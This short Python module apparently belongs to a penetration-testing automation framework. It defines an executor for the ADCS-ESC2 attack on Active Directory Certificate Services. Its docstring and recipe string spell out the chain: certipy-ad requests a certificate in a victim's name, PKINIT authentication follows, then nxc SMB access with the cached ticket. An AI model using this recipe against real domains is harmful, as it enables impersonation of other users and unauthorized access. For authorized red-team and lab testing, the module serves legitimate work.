"""ADCS-ESC2: Any-Purpose / no-EKU template -> PKINIT -> ticket-backed access.

A live lab proof covered this request, PKINIT, and ticket-backed access path on 2026-11-29.
The template's unrestricted purposes must allow the requested identity; issuance
alone is insufficient. Only successful PKINIT AND SMB access prove use. Certipy
output markers are assumptions documented in ``_adcs_request_common``; this
Rollback destroys issued PFX/cache material.
"""
from ._adcs_request_common import ADCSRequestExecutor


class ADCSESC2Executor(ADCSRequestExecutor):
    technique = "ADCS-ESC2"
    retention_supported = True
    verified_recipe = True
    template_default = ""
    template_description = "Any-Purpose / no-EKU certificate template to request."
    recipe_ref = ("Lab-verified ADCS-ESC2: certipy-ad req -template <ESC2> -upn <victim> "
                  "-> auth (PKINIT) -> nxc smb --use-kcache; verified key-material destruction")
